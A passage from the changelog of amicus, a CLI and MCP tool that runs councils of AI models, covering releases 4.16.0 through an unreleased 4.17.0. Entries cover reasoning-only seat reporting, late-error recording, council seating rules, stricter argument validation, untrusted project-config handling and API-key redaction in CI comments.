  of any `--json` refusal (validation, the budget gate) gain a top-level `notices` array when there
  is something to say, and have no such key otherwise; a `fanout` wave document's `notices` array
  (always present) carries the same. Today that is the project-level engine configuration notice,
  which still goes to stderr as well, and `fanout`'s council-member notices, which under `--json`
  are now carried in the wave document or the error envelope instead of stderr. With `--quiet`, a
  `fanout --json` refused before any document is written prints no envelope, so those notices are
  not shown. Other notices (a local-tool council run's start notice, the notices about the programs
  amicus starts) stay on stderr only. The schemas declare the field.
- **Council ledger rows record a seat lost to its reasoning channel.** A row of
  `council-ledger.jsonl` carries `promoted: true` when that model (alias and resolved model)
  ended the run with a bench seat that answered only in its reasoning channel and so was not
  counted as a review. A seat its once-only retry rescued is not marked; on a bench that repeats
  an alias, the shared row is marked when any of its seats was lost. The key is absent on every
  other row, so existing rows and readers are unchanged. (#257)

- **`amicus doctor` warns about a seat that keeps answering only in its reasoning channel.** A
  `seat-promotion` row ("Reasoning-only seats") warns when an alias — with the model it
  resolved to — had a seat lost that way in 2 of its last 3 council runs, names it with the count, and
  says to re-seat it. It only warns: `doctor`'s exit code does not move. It reads the ledger's
  `promoted` field, so it cannot fire until two council runs have been recorded by 4.17.0 or
  later, nor where the config directory starts empty on every run, as in amicus's own
  council-review workflow; a CI job that keeps its config directory between runs can fire it. A
  check inside `council run` itself is not part of this. (#257)

### Changed

- **Values that begin with a dash are no longer accepted for MCP tool arguments such as tags, ids
  and names.** The tool schemas refuse them, and `--tag` on the command line follows the same pattern.
- **A task id that begins with a dash is refused on the command line too,** as it already was over
  MCP (`status`, `abort`, `read`, `resume`, `continue` and the other commands that take an id). The
  Council Workspace no longer lists or opens a council run whose id begins with a dash.
- **Numeric MCP tool arguments are checked against the values the command accepts.** `timeout`,
  `timeoutMinutes`, `contextTurns` and `contextMaxTokens` must be whole positive numbers (the two
  counts at most 999999999) and `maxCost` a positive number; a fraction, zero or a negative value is
  refused by the tool's schema.
- **Over MCP, a project whose path holds a character Amicus will not pass to a child process** (a
  control character, or a Unicode line or paragraph separator) is still refused by the tools that
  start a run; the message now says to move or rename the folder.
- **Over MCP, a pack whose values are not of the documented type is now refused.** A number or
  `true`/`false` written in quotes (`"timeout": "30"`, `"noUi": "true"`), or a list entry that is not
  text or holds a comma, is refused with a message naming the pack and the field; write the value
  unquoted. The command line still accepts such a pack, so the stricter check applies to MCP calls only.
- **Helper programs start in a dedicated empty folder.** Amicus starts the programs it runs that do
  not need the project (npm, `claude`, `netstat`, `lsof`, the background catalog refresh) in
  `empty-workdir` inside the amicus config folder, created empty on first use. When that folder
  holds anything, or is not a plain folder, amicus does not start the program there, never empties
  the folder, and says once on stderr what it does instead: `amicus update` does not run, the
  catalog is not refreshed in the background, the engine checks skip the global npm folder, amicus
  registers itself by editing the Claude Code configuration file, and an engine is stopped only
  through the SDK's own stop. `amicus doctor` has a row for the folder.
- **A PATH entry inside the folder amicus is run from is not used to find helper programs,** unless
  that folder is a filesystem root, your home folder or a folder above it. On Windows amicus says so
  on stderr, once for that folder.
- **The engine is started with the folder that holds it first on PATH.** Amicus finds the engine on
  PATH only and puts its folder first for the engine's start; the programs the engine runs inherit
  that PATH.
- **No empty PATH entry when PATH starts empty or unset.** The PATH amicus gives the engine and the
  GUI no longer gains an empty entry, which macOS and Linux read as the current folder; and the
  folder above amicus's own package is searched for the engine only when it is a `node_modules`
  folder.
- **Over MCP, amicus waits at most 5 s for the folders the client declares.** One request is made
  per server and shared by the calls that arrive while it is open. A client that does not answer in
  time, or whose request fails, counts as having declared no folder for the rest of the server's
  life, and amicus logs that once. Before, a call could wait up to 60 s.
- **`amicus update` says when npm cannot be found on PATH:** it reports that npm could not be
  started from its installed location and asks you to run `npm install -g amicus@latest` yourself.
- **Project-level engine configuration is no longer loaded unless trusted.** A project's own
  `opencode.json`, `opencode.jsonc` and `.opencode/` directory are now ignored by every command
  that starts the engine (`start`, `continue`, `resume`, `fanout`, `council run`,
  `models --check --live`, the MCP tools and the GUI), and Amicus no longer copies MCP servers from
  a project's `opencode.json`, with or without `--no-mcp`. Your global configuration
  (`~/.config/opencode/`) and a file you name with `--mcp-config` are unaffected. To trust a
  project, pass `--trust-project-config`, set `AMICUS_TRUST_PROJECT_CONFIG=1`, or set
  `"trustProjectConfig": true` in the amicus config; any other value leaves the project untrusted.
  The environment variable and the config key trust every project, including any directory an MCP
  tool call names as its project.
  An explicit false on the command line (`--trust-project-config=false`, `=0` or
  `--no-trust-project-config`) overrides the environment and the config. The flag is accepted only
  by the commands that start the engine; elsewhere, with any other value, or given twice with one
  trust and one no, it is a usage error. The MCP tools honour only the environment variable and the
  config key. An `OPENCODE_DISABLE_PROJECT_CONFIG` your own environment sets is respected. When
  project-level configuration was present and ignored, a one-line notice on stderr names what was
  ignored and how to trust the project; a trust setting that could not be applied is always named.
  Under `--json` the same sentence is also an entry of the stdout document's `notices` array.
  Under the MCP server the notice names no opt-in route; the results of `amicus_start`,
  `amicus_resume`, `amicus_continue`, `amicus_fanout` and `amicus_council_run` carry it once (a
  `notices` entry and a text line), a tool that runs a CLI child also writes it to the run's
  `debug.log`, and a setting that could not be applied on the shared engine also goes to the MCP
  server's own stderr. The MCP shared engine keeps the setting it started with: when the setting has
  changed since, an `amicus_start` result on that engine describes what the engine does and says that
  restarting the MCP server applies the current setting. When a project is not trusted, its
  root-level instruction files (`AGENTS.md`, `CLAUDE.md`, `CONTEXT.md`, at the project root and in
  its parents) are not loaded by the engine either (the engine's behaviour, read in its source and not
  verified by amicus), and amicus prints no notice for those files. Instruction files in
  subdirectories are still attached by the engine when a file there is read. A relative `instructions` entry in your global engine configuration no longer resolves
  against the project directory.
  See [docs/configuration.md](docs/configuration.md#project-level-engine-configuration).

- **The Council Review workflow's pre-flight now stops a seat that would review as a model the
  alias map did not choose.** A seat missing from `.github/amicus-ci-aliases.json` used to resolve
  silently to the pin the installed amicus ships; now a partial map fails the run before any
  spend with one line naming each missing seat and the pin it would have used. **Upgrade note
  for reusable-workflow callers:** a caller with NO alias map on its base branch now fails the
  pre-flight too, unless it sets the new `allow_shipped_aliases: true` input (default `false`),
  which accepts the shipped pins and says so in a warning. Add a map (or pass full model ids) to
  keep reviewing with models you chose. This repository's own PRs are unaffected: its map binds
  every seat its bench uses.
- **The Council Review sticky comment names why each lost seat was lost.** A "Lost seats"
  section lists each seat that did not review with the cause the run recorded, or "answered with
  reasoning only" for a seat that answered only in its reasoning channel. Each cause is redacted
  inside the workflow (provider key shapes and key ids, so a gap in the installed release's own
  redaction cannot reach the PR), collapsed to one line, capped at 300 characters, rendered as
  inert code and passed through the comment's existing neutralizer. The section is bounded
  (12 seats). When the whole comment would exceed 58,000 bytes, which keeps it under GitHub's
  comment limit, the workflow now posts a short comment that points at the check run and the
  evidence artifact instead.
- **The sticky comment's key redaction matches the main redactor's shapes.** The Council Review
  workflow redacts, inside its own step, a bare key of these formats wherever it sits in a lost
  seat's cause: `sk-or-`, `sk-ant-`, `sk-proj-`, legacy `sk-` (32 or more letters and digits), `AKIA`,
  `ghp_`, `AIza`, and (new) OpenAI service-account `sk-svcacct-` and admin `sk-admin-` keys, xAI
  `xai-` and Groq `gsk_` keys, plus `/keys/<id>` URLs, key query parameters and private-key blocks.
  A loose prefix is redacted only when the text after it looks like key material, so a hyphenated
  word that contains one stays a word. The four new formats are ASSUMPTIONS, not vendor-verified: a
  key must have at least 40 letters, digits, `_` or `-` after its prefix, and a shorter key of those
  formats is not matched. Not matched: GitHub tokens other than `ghp_` (`github_pat_`, `gho_`), other
  vendors' formats, and a `/keys/<id>` that is JSON-escaped or percent-encoded. Invisible
  format characters (the whole Unicode Cf category plus U+034F) are removed before redaction, so a
  key split by one is redacted whole; a key split by a line break, or written with escaped or
  encoded hyphens, is still not matched.

- **A solo answer that is only the model's reasoning now says so.** When the engine's last
  message carried reasoning and no text, the reasoning is printed as the answer (unchanged since
  4.14.0) and nothing said what it was. `amicus start`, `amicus continue` and `amicus resume` now
  follow it with one line on stderr — `Note: the text shown is the model's reasoning — it
  answered only in its reasoning channel (40332 reasoning / 1 output tokens, finish 'stop').`,
  with `token usage not reported` in place of the counts when the provider reported none. stdout
  stays the model's text; a `--json` run prints no note and its document carries the fact as
  data (`promoted: true`, unchanged). The MCP `amicus_read` result (`summary` mode) carries the
  same line inside its fenced text, after the model header. (#257)

- **`amicus fanout` marks that leg too.** A fanout leg whose answer is only the model's reasoning
  now has the same `Note:` line printed right after its text, inside its own section, in
  `amicus fanout`, `amicus fanout --retry-failed` and `amicus read <waveId>`. A wave's `--json`
  is unchanged (`promoted: true` on the leg). (#257)

- **A leg that showed no positive token count now records `usage.tokens: null`, not a row of
  zeros.** `pricing.js :: sumPerMessageUsage` started from zeros and added whatever each message
  reported, so "nothing was reported", the engine's all-zero placeholder block and a genuine
  report wrote the same `{ input: 0, output: 0, … }` into `progress.json`, the leg's
  `metadata.json`, the `--json` run and wave documents, a council's `runStats` rows and the
  spend ledger. It now returns `tokens: null` unless some message shows a positive count in
  some token field (a completed model call cannot have used zero input and zero output); any
  positive count, cache-only included, keeps the summed numbers. This supersedes the 4.14.0 note
  that the leg document and the spend ledger still carried the summed zeros. A wave total over
  legs that showed none is `null` too, and so is a subagent subtree whose billed child sessions
  showed none. Cost is unchanged: such a leg already resolved to `unknown` (`?`), never `$0`.
  `amicus watch` and the Workspace seat table show `—` for such a leg, and council notes say
  `token usage not reported`, as they already did. A leg that ends in an exception before any
  usage settles (for example a refused `--thinking` level) reads `tokens: null` as well.
- **`amicus spend` prints `—`, and `--json` / `amicus_spend` carry `tokens: null`, for a bucket in
  which no row reported a token count** (the `total`, each `byModel` entry, each `group`, and
  `wasted`), instead of a `0/0` beside a `?` cost; a bucket sums the rows that did report. The
  spend ledger keeps its schema version. Ledger rows written before this change that hold
  all-zero tokens are treated as not reported, because a completed call cannot have used zero
  tokens.

- **An error leg whose engine error message was blank now records the error's name as its death
  reason.** Where the engine's error carried a blank (whitespace-only) message, the leg's `reason`
  in `metadata.json` and its run document was that blank; it is now the error's name (for example
  `APIError`), or `Unknown model error` when the error has no name, so dead-leg notices print that
  name instead of an empty clause or `no reason recorded`. (N-01)

- **A council preset member is now seated when the router would launch it through a gateway whose catalog row is listed, not only when its own id is listed.** `council show`, `council run`, `fanout --council` and MCP all ask the same check, and it used to require the alias's own resolved id (for `gemini-pro`: `google/…`) in the cached catalog, so a user holding only an OpenRouter key lost every member whose direct row their catalog lacks, on every built-in preset. The check now also asks the router (`route-launch.js :: resolveRouteSync`, the synchronous core a launch uses: same alias, gateway-pairing, keys and default gateway mode) and seats the member when the executable id it returns is itself a catalog row. Per key set, with the frozen pins and synthetic catalogs the tests use (`tests/council-seat-route-matrix.test.js`): with an OpenRouter key, alone or with an OpenAI key, a Google key or every key, `frontier` seats `gpt-pro`, `opus` and `gemini-pro` (an OpenRouter-only or OpenRouter-plus-OpenAI user used to lose `gemini-pro`) and `budget` seats `minimax`, `qwen-coder` and `deepseek` (any such user without a DeepSeek key used to lose `deepseek`); a user alias pinned to a direct id whose OpenRouter twin is listed (for example a hand-pinned `openai/…-sol-pro`) is seated too; `free` is unchanged. With no OpenRouter key (no keys at all, or a direct key such as OpenAI only) nothing changes: `gemini-pro` and `deepseek` stay dropped, with the same reason, because the router cannot launch them. An id listed in neither form is still dropped, a local-provider member is unaffected, and an empty catalog still never causes the catalog drop (an alias that no longer resolves is still dropped, as before). A member whose own id is listed is still seated without a key check, so with no OpenRouter key `gpt-pro` (whose OpenRouter id is listed) stays seated and fails at launch with the router's own error; that is unchanged and left to the owner. The check uses the default gateway mode (`routing.prefer`) and cannot see a per-run `--gateway`: a member that used to be dropped up front and is now seated through OpenRouter fails at launch under `--gateway direct`, with the router's own error (`no_direct_key` when you hold no key for that vendor's direct API), reported as a lost seat. The seats launch through OpenRouter under their `openrouter/…` executable ids, which is what the leg record, the price lookup and cost gate, the spend ledger and the council ledger already key on; no routing notice is printed for an OpenRouter launch.

### Fixed

- **A temp, home or project folder spelled otherwise than the disk stores it is used at its stored
  spelling.** Examples: a Windows TEMP in its 8.3 short form (`C:\Users\RUNNER~1\AppData\Local\Temp`),
  or a macOS temp folder reached through `/var`, which the disk stores under `/private/var`. When a path
  begins with a folder amicus takes from the system or from your own settings (the temp folder, the home
  folder, the current folder, `AMICUS_PROJECT_DIR`, `AMICUS_PROJECT_ROOTS`, `AMICUS_CONFIG_DIR`),
  amicus now reads below it from the spelling the disk stores. So an `--out-dir` or a run directory under
  such a TEMP is accepted and used at that spelling instead of being refused as "not spelled as the
  folder stores it". A short or other spelling of a folder below it is still refused. The root an MCP
  client declares is used at its stored spelling too, and a path that lies in the project only by the
  project's stored spelling is answered in that spelling, not re-spelled with the project's short form.
- **The npm and claude lookups skip a PATH entry inside the working folder also when the entry is
  spelled otherwise** (through the macOS `/var` link, or with an 8.3 short name): such an entry is
  compared by the spelling the disk stores.
- **On macOS and Linux, a path an MCP tool argument names is judged as written as well as resolved.**
  A value written as a Windows share path (`\\host\share\...`) is refused by its text, as on Windows,
  before any file is looked at; before, it was read as a local file name below the project. A file path
  recorded in a session that climbs out with `..\` is not looked at on any platform. On macOS, the text
  rule for a network path makes no file call (it compares with the allowed roots exactly), and the check
  of whether the call's project holds the home folder reads a folder spelled from the home folder, not
  the project.
- **The Council Review workflow reviews a pull request of more than 300 files.** It builds the diff
  with git (the base branch and the pull request's head fetched into a bare repository, with no
  checkout) instead of the pull-request diff API, which refuses such a pull request. When the diff it
  shows the council is cut, the briefing first says how many bytes and files are shown of the totals.
- **Over MCP, a refused `amicus_start` or `amicus_continue` no longer uses up the one-time routing
  notice.** The notice is recorded as shown only after the call has been accepted.
- **A council run whose `events.jsonl` cannot be written says so.** The first failed write in a run
  directory is logged at warn level (later ones stay at debug level), since without that file
  `amicus watch` shows no progress.
- **MCP `amicus_status` shows `lateError`, and the MCP readers return file-derived text as one
  sanitized line.** `amicus_status` now shows N-01's `lateError` on a session and on each wave
  leg. For a call made over MCP, every string in the documents of `amicus_status`, `amicus_wait`,
  `amicus_list` and `amicus_abort`, and in `amicus_read` in `metadata` mode, is redacted, collapsed
  to one line of at most 800 characters with no escape, bidi or control characters, and has every
  `<` written as `&lt;`; a `status`, `mode` or `phase` outside its fixed list is shown as a
  placeholder. The text lines of these results that quote a model, a reason, a status or an error
  message are built from the same values. A `metadata` record that needs no change is returned
  byte for byte, and a metadata file that is not a JSON object is answered with one fixed sentence.
  `amicus status`, `amicus watch` and the Council Workspace read the same records unchanged.
- **The MCP readers name an outside council run's address, and MCP `amicus_abort` lists the ids
  it skipped.** For an id whose launch pointer names a council run directory outside the project,
  the not-found answer of `amicus_status`, `amicus_read` and `amicus_abort` now ends with the same
  hint the CLI prints (`amicus status` still prints it once). `amicus_abort` returns `refused`
  (each `id: reason`, one sanitized line) for a wave leg or council sub-wave id the session store
  refuses, where the CLI prints `Skipped, not written: …`. An id read from a run's files is shown
  there, and in `amicus_status`'s leg rows, only when it is a valid task id; otherwise it reads
  `(an id that cannot be shown)`.
- **The CLI's Workspace notice names the `--cwd` an outside run needs.** For a `council run` whose
  directory is outside the project (a local-tool run), the notice now offers
  `amicus watch <runId> --ui --cwd "<out-dir>"` (or `--cwd <your --out-dir>` when the directory
  cannot be shown safely), since the launch directory cannot find such a run.
- **The Council Workspace names where an outside run can be opened.** Its run-list row and its
  "Run unreadable" banner for a run whose directory is outside the project now show the same
  sentence the CLI prints, instead of the bare directory. (#281)
- **`status`, `abort`, `watch` and `list` say how to reach an outside run instead of a bare "not
  found".** Asked from the launch directory, the CLI still refuses a run whose directory is outside
  the project, but now adds where to address it. The directory is named, with an `amicus status <id> --cwd
  "<dir>"` command, only when the recorded path is a plain absolute local path (ASCII letters,
  digits and `_ - . / \`, no spaces, at most 400 characters); otherwise the message names no
  directory and asks for the `--out-dir` you launched the run with. The run id in it is the one you
  typed or the pointer's file name, never the file's contents, and the directory is never opened.
  (#281)
- **A local-tool council run says where to address it when it starts.** The CLI prints a Notice on
  stderr, in human and `--json` mode alike, naming the run directory and the
  `amicus status <runId> --cwd "<out-dir>"` command; the same `--cwd` works for `abort`, `list` and
  `watch`. (#281)
- **A council run whose directory is outside the project can be watched, listed and aborted
  again.** A run whose seats carry a local tool (`--tools read`, `grep`, `glob`, `bash`) must put
  `--out-dir` outside the project, and every reader of the launch directory's pointer refuses a
  run directory outside the project. So `status`, `abort`, `list`, `watch`, the MCP tools and the
  Council Workspace could not see such a run, and `abort` left it `running`. The run now also
  writes its pointer into its own directory, so `--cwd <out-dir>` (MCP: `project`) reaches it
  through the same fence, which is unchanged. This corrects the 4.4.0 pointer-fence entry's
  "Nothing legitimate is refused: a real `runDir` is always nested inside the project, enforced at
  creation time", which has been false since 4.9.8 added local tools. (#281)

- **An error that arrives after a leg's text is no longer dropped (N-01).** When the engine
  reported a provider error after a leg had already produced usable text (measured twice: an
  OpenRouter `Key limit exceeded (monthly limit)` on a CI council seat, and a local plan leg that
  had streamed 62 KB), the leg ended `complete` and the error reached no document. The leg keeps
  its status and its text, and the error now rides its record as `lateError`, in `metadata.json`
  and the `--json` run document, redacted first and then collapsed to one line of at most 800
  characters. `amicus start`, `amicus continue` and `amicus resume` print one line on stderr after
  the answer, `Note: the engine reported an error after this leg's text was produced: <the error>`,
  after the reasoning-only note when both apply; stdout is unchanged and a `--json` run carries it
  only as data. The spend ledger gains no column. The field is set only when no text or reasoning
  followed the error: the error is on the leg's last message with text or reasoning, or on a later
  one (reasoning counts as text here). A leg that produced more text or reasoning after an error,
  or that was refused at the client boundary and then streamed text, records no `lateError`; that
  error is then only in amicus's log line `Session error detected in assistant message`. An engine
  error whose message is blank is kept as the error's name (for example `APIError`; no status code
  is added), or as `Unknown model error` when it has no name; a message that is left empty once
  control characters are removed is kept as `(no message)`. Over MCP, `amicus_status` shows the
  field and `amicus_read` carries the note in `summary` mode. Not covered yet: human `amicus read <taskId>` and `amicus status` do not print the note,
  an interactive (GUI) session never detects the case, and the CI sticky comment does not list
  it. The run document gains one optional field, so the release that ships this is a minor
  version.

- **`amicus fanout` keeps it too.** A fanout leg's `metadata.json`, its run document and its entry in
  `wave.json` carry `lateError`, and the human output of `amicus fanout`, `amicus fanout
  --retry-failed` and `amicus read <waveId>` prints the same `Note:` line right after that leg's
  text, inside its own section. The wave document gains the same optional field (N-01).

- **A council keeps it on the leg's `runStats` row.** The row in `tally-input.json`, `tally.json`
  and `verdict.json` carries `lateError` for every leg that has one: a seat, judge or chair leg,
  their repair and relaunch legs, and a debate's rebuttal, re-vote, superseded and repair legs. It is emitted by the one row builder in the slot after `rescued`
  and before `usage`, so the tally-input row and the verdict row stay the same shape. The seat
  still counts as reviewed (`seatsReviewed` is unchanged) and the council ledger gains no column.
  `council-tally.schema.json` declares the field (N-01).

- **A council announces it.** Each leg whose `runStats` row carries `lateError` gets one `Notice:`
  line on stderr at the end of the run, naming the leg, quoting the error and saying what happened
  to its text (kept as it arrived; for a superseded or chair-attempt leg, or a judge, repair,
  relaunch or re-vote leg none of whose asks parsed, the run did not use it), and a `late-error`
  row under **What was lost** in `report.html` and `amicus council report`; a judge, chair or
  debate leg is named by its role (`the revote leg for gpt …`). These rows are
  render-only, like `unverified-repair` and `repair-refused`: the exit code, `degraded` and
  `seatsReviewed` never move, and an older `verdict.json` without the field renders nothing new. The
  Workspace cost panel marks that leg's status `· engine error after output`, with the error as the
  cell's tooltip except in blind mode, where a provider's text could name the model (N-01).

- **A council preset member that does not resolve is now announced with its reason on every fan-out surface.** `amicus fanout --council <name>` printed only `Notice: dropped unavailable council member(s): deepseek` (no reason) on stderr, and nothing at all under `--json`; the MCP `amicus_fanout` tool with `council` returned nothing about it. Now `fanout --council` prints `Notice: seat deepseek was not seated — resolved id is not present in the cached model catalog` (the same sentence `council run` announces); under `--json` that sentence is an entry of the wave document's `notices` array instead of a stderr line (also on the error wave when the server never starts; when the run is refused before any wave, by validation or the budget gate, the sentence is an entry of the stdout error envelope's `notices` array); and the `amicus_fanout` MCP acknowledgement carries `droppedMembers: [{member, reason}]` (the shape `amicus_council_run` returns) plus the same notice as an extra text block.

- **The built-in `frontier` council bench now seats `gpt-pro`.** A curated pin marked `gatewayOnly` (today only `gpt-pro`, whose direct OpenAI namespace serves no `-sol-pro` row) was still given a *derived* direct form, `openai/gpt-6.1-sol-pro`, an id that is in no catalog. So `amicus council show frontier` dropped the seat ("resolved id is not present in the cached model catalog") for every key set, and launching `gpt-pro` with an OpenAI key failed with `model_not_found`. The default alias table, the per-gateway route table and the audit provenance now agree that a `gatewayOnly` pin has no direct form: `gpt-pro` is `openrouter/openai/gpt-6.1-sol-pro`. Launching `gpt-pro` now behaves like this, by key set: an OpenRouter key (with or without an OpenAI key) resolves through OpenRouter (an OpenRouter-plus-OpenAI user used to get `model_not_found`); an OpenAI key alone stops with `no_openrouter_key` ("No OpenRouter API key is configured.") instead of `model_not_found`; `--gateway direct` stops with `gateway_conflict` ("This model must go through OpenRouter, but --gateway direct was forced.") instead of `model_not_found` or `no_direct_key`. A shipped pin whose OpenRouter route is delisted is still reported stale by `amicus models --check`. An OpenRouter-only user's `gemini-pro` seat is covered by the Changed entry above.

- **The Electron "no valid entry" refusal no longer claims Electron publishes no build for your platform.** When the `checksums.json` amicus trusts listed rows for the requested Electron version but none for your platform, the refusal said Electron "publishes no build for this platform" and the GUI was unavailable. That was a guess: the same table shape is produced by a corrupted row for your platform, and by a table holding only a prerelease key. It now says what the code knows: the table has no valid `<platform>-<arch>` entry for that version, the build could not be verified, and if your platform is supported the table is damaged or incomplete, so reinstall amicus. Nothing about the refuse-or-allow decision changed.
- **A GUI launch refused as `unlisted` no longer adds a `doctor --fix` pointer.** A GUI launch (`amicus start`, `amicus continue` or `amicus resume` without `--no-ui`, `amicus watch --ui`, and the `amicus setup` and `amicus aliases --ui` windows) appended "amicus doctor --fix (self-heal ... no reinstall ...)" after the refusal's own "reinstall amicus", which contradicts it, and `doctor --fix` would refuse the same artifact again. The refusal's own advice now stands alone, as it already does in `amicus doctor`'s interactive Electron row.
- **`amicus doctor --fix` no longer offers one command for several refused npx-cache copies.** When two or more different npx-cache copies of amicus were refused as `unlisted`, the hint named `npx -y amicus@latest doctor --fix`, which repairs only the `@latest` copy. The hint is now that command (and says it repairs the `@latest` copy only) when every refused copy shares one Electron directory, and otherwise reads "repair each copy with its own amicus" and lists the refused directories (sanitized, the first three, then "+N more"). Which npx copy the running MCP server actually resolved is still not measured, and the messages do not claim it.

- **`amicus doctor --fix` no longer deletes a live session-index row whose project was recorded as a relative path.** Starting the MCP server with a relative `AMICUS_PROJECT_DIR` (for example `./proj`) stored that relative spelling in `sessions-index.json`; the doctor then checked it against its own working directory, found nothing, and pruned the row, so `amicus read <id>` from another project lost the session. A relative project is now stored as an absolute path, and the stale-row prune treats any non-absolute row as unconfirmable, so a row already on disk is left alone: it is never pruned and never rewritten (it still resolves only from the directory it was written in).

## [4.16.2] - 2026-11-19

### Changed

- **The README opens with what Amicus does today.** The old opening described the council as a
  reviewer only (task mode shipped in 4.9.0), framed local models as a separate mode, and put the
  sidecar "underneath" the council. It now says why several model families beat one, then the
  three ways to use Amicus (review, task, sidecar), then local seats and headless CI. The
  "What is Amicus" council entry now covers task mode, and the local-models entry says a local
  seat is a full member and claims offline only for a council that is local end to end, chair
  included. (#305)
- **The package listings describe task work as well as review.** The descriptions in
  `package.json`, `.claude-plugin/plugin.json`, `.claude-plugin/marketplace.json`, `server.json`
  and the Chocolatey `amicus.nuspec` drop "parallel AI window" and say the council can do a task,
  not only review one. npm and the MCP Registry show the new text from this release. The plugin
  manifests take effect for anyone who adds the Amicus marketplace from the repository; the
  Chocolatey package is not published yet and will carry the new text when it is. (#305)

## [4.16.1] - 2026-11-11

### Changed

- **The shipped `second-opinion` skill's `MODEL-NOTES.md` seed carries three design-spec councils'
  lessons.** A new global rule: platform facts (plan tiers, permissions, product behaviour) fail
  in BOTH tiers, so verify Disputed findings as well as Confirmed ones, and don't rely on the chair
  to catch them. Also: inline the derived user guide when a spec promises user-facing behaviour.
  Per-model notes for deepseek, kimi, gpt, Claude, glm-5.3, minimax-m3 and gemini-pro, and a new
  `gpt-pro` chair section. The glm and minimax headings now name the v4.16.0 pins. The seed is
  copied only when no `MODEL-NOTES.md` exists, so an existing install keeps its own copy.

## [4.16.0] - 2026-11-11

### Changed

- **Seven curated pins move to the current generation.** Each new id and price was read from
  the live catalog on 2026-11-10. The direct Anthropic ids were confirmed against a live
  `/v1/models` listing; none is derived from the OpenRouter form.

  | alias | was | now | price (per Mtok in/out) |
  |---|---|---|---|
  | `gpt` | `gpt-5.6-terra` | `gpt-6.1-terra` | $2/$12 → $1/$5 |
  | `gpt-pro` | `gpt-5.6-sol-pro` | `gpt-6.1-sol-pro` | $4/$20 → $2/$10 |
  | `opus` | `claude-opus-5` | `claude-opus-5.5` / `claude-opus-5-5` | $5/$25 → $4/$20 |
  | `claude`, `sonnet` | `claude-sonnet-5` | `claude-sonnet-5.5` / `claude-sonnet-5-5` | $2/$10, unchanged |
  | `haiku` | `claude-haiku-4.5` / `claude-haiku-4-5-20251001` | `claude-haiku-5.5` / `claude-haiku-5-5` | $1/$5 → $0.10/$0.50 |
  | `fable` | `claude-fable-5.1` / `claude-fable-5-1` | `claude-fable-5.2` / `claude-fable-5-2` | $10/$50 → $8/$40 |

  `haiku`'s direct pin is now UNDATED, unlike the dated snapshot it replaces. `gpt-pro` stays
  gateway-only: the catalog serves no bare `openai/gpt-*-sol-pro` row. Every shipped Anthropic
  pin now has divergent dot/dash forms, which is why the "same model" fix below lands first.
  The offline Anthropic floor (`model-fetcher.ANTHROPIC_MODELS`) gains the four new direct ids,
  so a keyless or OpenRouter-only user does not see the new defaults as stale. The older rows
  stay. A stored alias that names an old id keeps working, since each one is still served. It
  is not migrated: `amicus aliases --review` offers the move. The frontier council bench
  (`gpt-pro`, `opus`, `gemini-pro`) is unchanged. Its rule is now stated as each vendor's
  flagship general model rather than its priciest: `codex` now out-prices `gpt-pro` but is a
  coding model, and `fable` now out-prices `opus`, but the owner keeps `opus` as Anthropic's
  seat; the two have not been compared on a council.
- **amicus is CLI-only, with no library API.** `package.json`'s `exports` named
  `./opencode-client` → `src/opencode-client.mjs`, a file that never existed, so
  `require('amicus')` has failed since v0.3.0. `exports` now lists only `./package.json`, the
  unused `main` field is gone, and `src/index.js` exposes only the five functions the CLI calls.
- The five hand-copied "drop `openrouter/`, take the vendor" parses now share one helper,
  `splitVendorId` in `src/utils/provider-registry.js`. Behaviour is unchanged.

### Removed

- Unused modules `src/context.js`, `src/context-compression.js`, `src/drift.js` and
  `src/environment.js`, and the uncalled session CRUD and sub-agent functions in
  `src/session-manager.js`. Real sessions go through `src/sidecar/session-utils.js`.
- The never-emitted `[AMICUS_CONFIG_UPDATE]` notice: its helpers (`computeConfigHash`,
  `buildAliasTable`, `checkConfigChanged`) had no caller, and the sidecar skill's instruction to
  act on it is gone.
- Helpers with no caller outside their own tests: `executeMode`, `createChildSession`,
  `listSessions`, `isToolPartLive`, `extractTimestamp`, `fetchAllModels`, `normalizeModelId`,
  `isValidPrimaryAgent`, `getProvider`, `getSessionId`, `setCostTier`, and the deprecated
  `validateBriefingContent` / `validateProjectPath` aliases.
- The `dotenv` dependency. Only two unshipped benchmark scripts used it; they now call Node's
  built-in `process.loadEnvFile()`.

### Fixed

- **Pinning an Anthropic alias to its shipped OpenRouter form no longer reads as "a different
  model".** Anthropic ids are dotted on OpenRouter and dashed on the direct API
  (`openrouter/anthropic/claude-haiku-4.5` and `anthropic/claude-haiku-4-5-20251001` are one
  model), but five places decided "same model?" by stripping the `openrouter/` prefix and
  comparing strings. A config pinning `haiku` or `fable` to its own shipped OpenRouter route got
  a false alias-shadow notice on every council run, the review picker and alias proposals treated
  it as off the shipped pin, the alias list dropped its "same model as shipped, other gateway"
  note, and setup could pin the gateway form "because it differs". One shared `sameModel`
  (`src/utils/curated-models.js`) now also equates the two forms of any SHIPPED route pair, and
  all five sites use it. It matches a pair only by its exact ids and never rewrites dots to
  dashes, so neither an uncurated id nor a bare dotted id (served by no gateway) is matched by
  guesswork.
- **`amicus models --check --json` now reports shipped-pin drift.** The text path prints a
  "Pinned fallback drift" block when a curated pin is behind the live catalog, but the JSON
  audit document never carried those findings: a script reading `driftedCount: 0` saw a clean
  audit while the terminal warned. (`drifted` covers STORED user aliases, a different finding.)
  The document gains two additive fields, `fallbackDrift` (one row per finding: `kind`
  `family` or `sibling`, `alias`, `pinned`, `live`) and `fallbackDriftCount`, declared in
  `schemas/alias-audit.schema.json`. Both paths now read one function
  (`src/sidecar/models-fallback-drift.js`), so they cannot fork again. As in the text path,
  this drift never changes the exit code.
- **`amicus init` and postinstall no longer wipe an unparseable Claude config.** When
  `~/.claude.json` or `claude_desktop_config.json` failed to parse (one trailing comma was
  enough), registration started from an empty object and wrote back only the amicus entry,
  deleting the user's other MCP servers. The file is now left untouched, a warning names it,
  `amicus init` reports the step as failed, and successful writes are atomic. A symlinked
  config (dotfile managers) stays linked: the write goes to the real target. An empty
  (0-byte or whitespace-only) file is still initialized, as before.
- **Saving amicus config no longer discards a `config.json` that fails to parse.** Every
  read-modify-write caller (alias picks, onboarding and migration flags, provider and key setup,
  presets) treated an unparseable file as empty, so one typo cost every alias and preset with
  no message. `saveConfig` now copies the original to `config.json.corrupt-<timestamp>` first
  and warns (each copy gets a unique name), and refuses to write when the file exists but
  cannot be read.
- **A transient read failure no longer shrinks council `run.json` or the global session index
  to a stub.** On Windows, antivirus often holds a just-written file. Only a missing file now
  counts as empty: run-state writes retry a locked file briefly and then throw rather than
  overwrite (keeping `runId`, `status` and an `aborted` status), and the session index skips
